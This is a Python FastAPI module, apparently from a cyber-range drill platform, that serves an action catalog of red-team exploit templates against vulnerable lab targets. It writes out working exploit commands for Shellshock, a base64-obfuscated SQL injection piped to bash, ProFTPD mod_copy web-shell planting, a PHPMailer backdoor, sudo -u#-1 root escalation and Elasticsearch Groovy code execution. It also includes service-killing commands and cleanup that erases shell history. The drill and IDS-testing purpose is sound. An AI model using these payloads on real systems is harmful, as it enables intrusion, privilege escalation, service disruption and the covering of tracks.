"""Editable IF-01 action catalog and V1.0 reference entries."""
from fastapi import APIRouter, HTTPException
from pydantic import BaseModel, ConfigDict, Field

import repository as repo

router = APIRouter(prefix='/validation/action-mappings')

# ── 机器判据与可执行模板（动作执行引擎 M3，2026-11-30）──
# success_judge=引擎 grep 判据（success_criteria 保留为人读说明）；
# sqli 模板用 base64 包裹（引号免疫，__TIP__ 解码后按 target_ip 替换）。
CSLE_MACHINE = {
    'ExploitCsleShellshock': {
        'command_template': "curl -s -H 'User-Agent: () { :; }; echo Content-Type: text/plain; echo; /bin/echo DRILL_RCE_OK' http://{target_ip}/cgi-bin/vulnerable",
        'success_judge': 'DRILL_RCE_OK',
    },
    'ExploitCsleHeartbleed': {
        'command_template': 'nmap --script ssl-heartbleed -p 443 {target_ip}',
        'success_judge': 'VULNERABLE',
    },
    'ExploitCsleSqli': {
        'command_template': 'echo Y3VybCAtcyAtWCBQT1NUIC1kICJ1c2VybmFtZT0nIE9SICcxJz0nMScgLS0gJnBhc3N3b3JkPXgiIGh0dHA6Ly9fX1RJUF9fL2xvZ2luLnBocCA+L2Rldi9udWxsCmN1cmwgLXMgLVggUE9TVCAtZCAidXNlcm5hbWU9JyBVTklPTiBTRUxFQ1Qgc2VjcmV0LGRhdGEgRlJPTSBzZWNyZXRzIC0tICZwYXNzd29yZD14IiBodHRwOi8vX19USVBfXy9sb2dpbi5waHA= | base64 -d | sed "s/__TIP__/{target_ip}/g" | bash',
        'success_judge': 'FLAG{',
    },
    'ExploitCsleProftpd3306': {
        'command_template': "bash -c \"printf 'USER victim\\r\\nPASS ftp3306\\r\\nSITE CPFR /opt/payload.php\\r\\nSITE CPTO /var/www/html/x.php\\r\\nQUIT\\r\\n' | timeout 5 nc {target_ip} 21 >/dev/null; curl -s http://{target_ip}/x.php?c=id\"",
        'success_judge': 'uid=',
    },
    'ExploitCslePhpmailer10033': {
        'command_template': 'bash /opt/exploit.sh {target_ip} && curl -s http://{target_ip}/backdoor.php?c=id',
        'success_judge': 'uid=',
    },
    'ExploitCsleSudo0426': {
        'command_template': "bash -c \"sshpass -p ftp3306 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null victim@{target_ip} 'sudo -u#-1 id' 2>/dev/null\"",
        'success_judge': 'uid=0',
    },
    'ExploitCsleEs1427': {
        'command_template': "bash -c 'curl -s -X POST http://{target_ip}:9200/_search -H \"Content-Type: application/json\" --data-binary @- <<JSON\n{\"size\":1,\"script_fields\":{\"exp\":{\"script\":\"java.lang.Math.class.forName(\\\"java.lang.Runtime\\\").getRuntime().exec(\\\"id\\\").getText()\"}}}\nJSON'",
        'success_judge': 'uid=',
    },
}


# ── CybORG 红方九动作固定字段（动作执行引擎，2026-11-30 设计文档 §五）──
# 词表固定：接口只认这九个名字；ExploitCsle* 为 ExploitRemoteService 的内部选择器。
# 命令为 Kali 一期实现基线（手册实测命令）；success_judge 三形态（子串/re:|任一）。
CYBORG_ENTRIES = {
    'DiscoverRemoteSystems': {
        'command_template': 'nmap -sn -n {cidr}',
        'success_judge': 're:[1-9][0-9]* hosts? up',
        'expected_output': '存活主机清单（≥1 即成功）',
        'attck': 'TA0043', 'alert_sids': [],
    },
    'ServiceDiscovery': {
        # params.mode=aggressive/stealth 两档；激进 1 步易告警，隐蔽 3 步低速率
        'command_template': "bash -c 'if [ \"{mode}\" = stealth ]; then nmap -sS -sV --version-intensity 2 -T2 -n {target_ip}; else nmap -sV --version-intensity 5 -T4 -n {target_ip}; fi'",
        'success_judge': 're:[0-9]{1,5}/tcp +open',
        'expected_output': '开放端口与服务版本清单',
        'attck': 'TA0043', 'alert_sids': ['ET 1:2016159 NMAP Scripting UA（激进档预期）'],
    },
    'DiscoverDeception': {
        'command_template': 'nmap -sV {target_ip}',
        'success_judge': '可疑诱饵端口清单（非空）',
        'judge_hook': 'deception_scan',
        'expected_output': 'banner 与服务指纹错配的端口清单',
        'attck': 'TA0007', 'alert_sids': [],
    },
    'ExploitRemoteService': {
        # 命令由 params.exploit_id 路由到内部选择器（ExploitCsle* 实现库）动态解析
        'command_template': '',   # 引擎按 exploit_id 填充
        'success_judge': '',      # 随选择器
        'expected_output': '会话/凭据/利用输出标记（随 exploit_id）',
        'attck': 'TA0008/TA0001', 'alert_sids': [],
    },
    'PrivilegeEscalate': {
        'command_template': '',   # judge_hook=privesc 三层调度
        'success_judge': 'uid=0|(root)',
        'judge_hook': 'privesc',
        'enum_template': 'sudo -l 2>&1; find / -perm -4000 -type f 2>/dev/null | head -20',
        'expected_output': '提权尝试记录（uid 变化或失败原因）',
        'attck': 'TA0004', 'alert_sids': [],
    },
    'DegradeServices': {
        'command_template': "bash -c 'for i in 1 2 3; do pkill -f \"{service}\" 2>/dev/null; sleep 2; done; true'",
        'success_judge': '探活由通变不通',
        'judge_hook': 'degrade_probe',
        'expected_output': '前后探活对比（before/after HTTP 码）',
        'attck': 'TA0040', 'alert_sids': [],
    },
    'Impact': {
        # 经既有 RCE 通道；本平台无 OT 靶标，映射现有业务服务（apache/redis 等）。
        # impact_probe 钩子：中继 kill+清状态 → 原始通道探活确认不通（§五-8）
        'command_template': "bash -c 'pkill -f \"{service}\" 2>/dev/null; rm -f /var/run/{service}.pid 2>/dev/null; rm -f /tmp/{service}.state 2>/dev/null; true'",
        'judge_hook': 'impact_probe',
        'success_judge': '',
        'expected_output': '服务进程终止确认',
        'attck': 'TA0040', 'alert_sids': [],
    },
    'Withdraw': {
        'command_template': "bash -c 'for f in {artifacts}; do rm -f \"$f\" 2>/dev/null; done; history -c; true'",
        'success_judge': '',
        'expected_output': '工件清理与会话清零',
        'attck': 'TA0005', 'alert_sids': [],
    },
    'Sleep': {
        'command_template': 'sleep {duration}',
        'success_judge': '',   # 空判据=恒真
        'expected_output': '无（不产生告警即为预期）',
        'attck': '', 'alert_sids': [],
    },
}
CYBORG_NAMES = tuple(CYBORG_ENTRIES)
COLLECTION = 'validation_action_mappings'
CATALOG = 'catalog'
DEFAULT_VERSION = 'validation/1'
REFERENCE_ACTIONS = {
    'DiscoverRemoteSystems': ('发现远程系统', '1'),
    'ServiceDiscovery': ('服务发现', '激进 1 / 隐蔽 3'),
    'DiscoverDeception': ('发现诱饵', '2'),
    'ExploitRemoteService': ('远程服务利用', '4'),
    'PrivilegeEscalate': ('权限提升', '2'),
    'DegradeServices': ('服务降质', '2'),
    'Impact': ('影响', '2'),
    'Withdraw': ('撤离', '1'),
    'Sleep': ('等待', '1'),
}

# CSLE 复刻靶标的 exploit 条目（C5 收口 2026-11-25）：命令模板 + 成功判据 + 预期告警 sid，
# 素材取 C2–C4 已实测触发命令。带 simulation_steps（文档对照语义，受理时明确拒绝执行）
# ——通用命令模板执行器为独立后续项，落地后再摘掉该标记接入执行。
# 预期告警对照见 offline/rules/CSLE签名对照.md（DRILL 自定义规则 sid 10001xx 段）。
CSLE_EXPLOIT_ENTRIES = {
    'ExploitCsleShellshock': {
        'action_name': 'ExploitCsleShellshock',
        'label': 'CSLE Shellshock 利用',
        'description': 'CVE-2014-6271 靶标（target-csle-shellshock, 80/cgi-bin/vulnerable）',
        'exploit_id': 'csle-shellshock',
        'cve': ['CVE-2014-6271'],
        'command_template': "curl -s -H 'User-Agent: () { :; }; /bin/touch /tmp/pwn' http://{target_ip}/cgi-bin/vulnerable",
        'success_criteria': '靶机容器内 /tmp/pwn 生成（www-data 命令执行；注入命令用绝对路径，cgid PATH 无 /usr/bin）',
        'expected_alerts': ['Talos 1:31978 OS-OTHER Bash CGI environment variable injection attempt (http_header)'],
        'simulation_steps': '1',
    },
    'ExploitCsleHeartbleed': {
        'action_name': 'ExploitCsleHeartbleed',
        'label': 'CSLE Heartbleed 探测',
        'description': 'CVE-2014-0160 靶标（target-csle-heartbleed, openssl 1.0.1e s_server 443）',
        'exploit_id': 'csle-heartbleed',
        'cve': ['CVE-2014-0160'],
        'command_template': 'nmap --script ssl-heartbleed -p 443 {target_ip}',
        'success_criteria': 'nmap 输出 VULNERABLE（心跳响应泄漏内存）',
        'expected_alerts': ['Talos 1:30514-30517/30777 系 SERVER-OTHER OpenSSL large heartbeat response（响应侧 to_client，443）'],
        'simulation_steps': '1',
    },
    'ExploitCsleSqli': {
        'action_name': 'ExploitCsleSqli',
        'label': 'CSLE SQL 注入利用',
        'description': 'SQL 注入靶标（target-csle-sqli, 80/login, 自写精简应用, 注入类无 CVE 编号）',
        'exploit_id': 'csle-sqli',
        'cve': [],
        'command_template': "curl -s -X POST -d \"username=' OR '1'='1' -- &password=x\" http://{target_ip}/login.php  # 拖库: username=' UNION SELECT secret,data FROM secrets -- ",
        'success_criteria': '响应出现登录绕过（Welcome + 用户列表）；UNION 拖库返回 FLAG{sql_injection_docked}',
        'expected_alerts': ['DRILL 1:1000101（sqli OR 1=1 注入特征）'],
        'simulation_steps': '1',
    },
    'ExploitCsleProftpd3306': {
        'action_name': 'ExploitCsleProftpd3306',
        'label': 'CSLE ProFTPD mod_copy 利用',
        'description': 'CVE-2015-3306 靶标（target-csle-proftpd-3306, 21 ftp + 80 http）',
        'exploit_id': 'csle-proftpd-3306',
        'cve': ['CVE-2015-3306'],
        'command_template': "ftp 凭据 victim/ftp3306 登录 → SITE CPFR /opt/payload.php → SITE CPTO /var/www/html/x.php → curl 'http://{target_ip}/x.php?c=id'",
        'success_criteria': 'GET /x.php?c=id 返回 uid=33(www-data)——mod_copy 搬运 payload 成 RCE',
        'expected_alerts': ['DRILL 1:1000102（SITE CPFR mod_copy 特征, ftp 21）'],
        'simulation_steps': '1',
    },
    'ExploitCslePhpmailer10033': {
        'action_name': 'ExploitCslePhpmailer10033',
        'label': 'CSLE PHPMailer 利用',
        'description': 'CVE-2016-10033 靶标（target-csle-phpmailer-10033, 80, webroot=/www）',
        'exploit_id': 'csle-phpmailer-10033',
        'cve': ['CVE-2016-10033'],
        'command_template': 'bash /opt/exploit.sh {target_ip}  # 镜像内置原版 opsxcq exploit.sh（multipart POST sender 注入 -X 写 /www/backdoor.php）',
        'success_criteria': 'GET http://{target_ip}/backdoor.php?cmd=id 返回 uid=33（Subject 原文执行）',
        'expected_alerts': ['DRILL 1:1000103（sender 注入 -X 写 backdoor.php 特征）'],
        'simulation_steps': '1',
    },
    'ExploitCsleSudo0426': {
        'action_name': 'ExploitCsleSudo0426',
        'label': 'CSLE sudo 提权',
        'description': '老版本 sudo 提权靶标（target-csle-sudo-0426, 22 sshd, 凭据 victim/ftp3306）',
        'exploit_id': 'csle-sudo-0426',
        'cve': ['CVE-2010-0426', 'CVE-2019-14287'],
        'command_template': "ssh victim@{target_ip}  # 凭据 ftp3306, ssh 会话天然带 tty → sudo -u#-1 find -exec id \\;",
        'success_criteria': '输出 uid=0(root)——CVE-2019-14287 语义（sudo -u#-1 绕过用户限制；1.7.2/1.8.13 均受影响）',
        'expected_alerts': [],
        'alert_note': '本地提权不产生网络特征（SSH 加密隧道内），IDS 侧无预期告警——演练判定只看命令输出',
        'simulation_steps': '1',
    },
    'ExploitCsleEs1427': {
        'action_name': 'ExploitCsleEs1427',
        'label': 'CSLE Elasticsearch Groovy 利用',
        'description': 'CVE-2015-1427 靶标（target-csle-es1427, 9200, ES 1.4.2 + openjdk8）',
        'exploit_id': 'csle-es1427',
        'cve': ['CVE-2015-1427'],
        'command_template': "POST http://{target_ip}:9200/_search body: {\"script_fields\":{\"exp\":{\"script\":\"java.lang.Math.class.forName(\\\"java.lang.Runtime\\\").getRuntime().exec(\\\"id\\\").getText()\"}}}",
        'success_criteria': '响应 fields.exp.value 回显 uid=0(java)——Groovy 沙箱绕过 RCE（需有样例文档, 由 startup 写入 blog/user 索引）',
        'expected_alerts': ['DRILL 1:1000104（_search script_fields getRuntime 特征, 9200）'],
        'simulation_steps': '1',
    },
}


class ActionMapping(BaseModel):
    model_config = ConfigDict(extra='forbid', str_strip_whitespace=True)
    action_name: str = Field(pattern=r'^[A-Za-z][A-Za-z0-9_.-]{0,63}$')
    label: str = Field(min_length=1, max_length=64)
    description: str = Field(default='', max_length=400)


def catalog():
    record = repo.read(COLLECTION, CATALOG)
    if record is None:
        defaults = {'revision': 3, 'reference_seeded': True, 'exploit_seeded': True, 'items': {
            'HttpServiceCheck': {
                'action_name': 'HttpServiceCheck',
                'label': 'HTTP 服务验证',
                'description': '检查拓扑中已标记的 HTTP 目标服务。',
            },
        }}
        _add_reference_entries(defaults)
        _add_exploit_entries(defaults)
        return defaults
    # 引擎字段（CYBORG_ENTRIES）与 exploit 条目同理：代码是唯一权威来源，随版本无条件刷新
    # （非落库——catalog 读路径直补，存量库零迁移；2026-11-30）
    refreshed = False
    for name, fields in CYBORG_ENTRIES.items():
        entry = record['items'].get(name)
        if entry is None:
            record['items'][name] = {'action_name': name, **fields}
            refreshed = True
        elif any(entry.get(k) != v for k, v in fields.items()):
            entry.update(dict(fields))
            refreshed = True
    if record.get('reference_seeded') and record.get('exploit_seeded') and not refreshed:
        return record
    with repo.transaction():
        record = repo.read(COLLECTION, CATALOG)
        migrated = False
        if not record.get('reference_seeded'):
            _add_reference_entries(record)
            record['reference_seeded'] = True
            migrated = True
        if not record.get('exploit_seeded'):
            _add_exploit_entries(record)
            record['exploit_seeded'] = True
            migrated = True
        if migrated:
            _save(record)  # 一次迁移统一涨一版（_save 内 revision += 1）
    return record


def _add_reference_entries(record):
    for name, (label, steps) in REFERENCE_ACTIONS.items():
        entry = record['items'].setdefault(name, {'action_name': name, 'label': label, 'description': ''})
        entry['simulation_steps'] = steps
        # 动作执行引擎（2026-11-30）：九条目从文档对照态激活——代码侧固定字段覆盖合并
        fields = CYBORG_ENTRIES.get(name)
        if fields:
            entry.update(dict(fields))
            entry.pop('doc_reference_only', None)


def _add_exploit_entries(record):
    """CSLE exploit 条目随代码版本刷新（字典只读，代码是唯一权威来源）。"""
    for name, entry in CSLE_EXPLOIT_ENTRIES.items():
        merged = dict(entry)
        merged.update(CSLE_MACHINE.get(name, {}))
        record['items'][name] = merged


def _entry(mapping, previous=None):
    payload = mapping.model_dump()
    reference = REFERENCE_ACTIONS.get(mapping.action_name)
    steps = reference[1] if reference else (previous or {}).get('simulation_steps')
    if steps:
        payload['simulation_steps'] = steps
    return payload


def dictionary_version(record):
    return f"validation/{record['revision']}"


def entry_for(record, action_name):
    """动作名 → 可执行条目（含 command_template）或 None（未配置/文档对照态）。
    ExploitRemoteService 按 params.exploit_id 路由到 ExploitCsle* 内部选择器；
    词表固定原则：接口只见九名，选择器条目不外露。"""
    entry = record['items'].get(action_name)
    if not entry:
        return None
    merged = dict(entry)
    if action_name == 'ExploitRemoteService':
        # 动态路由条目：模板空是常态，可执行性由受理层 route_exploit 校验（2026-11-30）
        exploit_id = (merged.get('exploit_id') or '').strip()
        return merged, exploit_id
    if not merged.get('command_template') and not merged.get('judge_hook'):
        # 钩子驱动条目（PrivilegeEscalate 等）模板可空——执行体在引擎钩子里
        return None
    return merged, None


def route_exploit(record, exploit_id):
    """exploit_id → ExploitCsle* 内部选择器条目（无则 None）。"""
    if not exploit_id:
        return None
    for item in record['items'].values():
        if item.get('exploit_id') == exploit_id and item.get('command_template'):
            return dict(item)
    return None


def _save(record):
    record['revision'] += 1
    repo.put(COLLECTION, CATALOG, record)


@router.get('')
def list_mappings():
    record = catalog()
    items = sorted(record['items'].values(), key=lambda item: item['action_name'].casefold())
    return {'data': {'dictionary_version': dictionary_version(record), 'items': items}}


@router.post('', status_code=201)
def create_mapping(mapping: ActionMapping):
    # 动作映射编辑已关闭（字典只读）：IF-01 受理语义依赖稳定的字典版本，线上不接受运行期增删
    raise HTTPException(403, '动作映射编辑已关闭（字典只读）')


@router.put('/{action_name}')
def update_mapping(action_name: str, mapping: ActionMapping):
    # 动作映射编辑已关闭（字典只读）：IF-01 受理语义依赖稳定的字典版本，线上不接受运行期增删
    raise HTTPException(403, '动作映射编辑已关闭（字典只读）')


@router.delete('/{action_name}')
def delete_mapping(action_name: str):
    # 动作映射编辑已关闭（字典只读）：IF-01 受理语义依赖稳定的字典版本，线上不接受运行期增删
    raise HTTPException(403, '动作映射编辑已关闭（字典只读）')
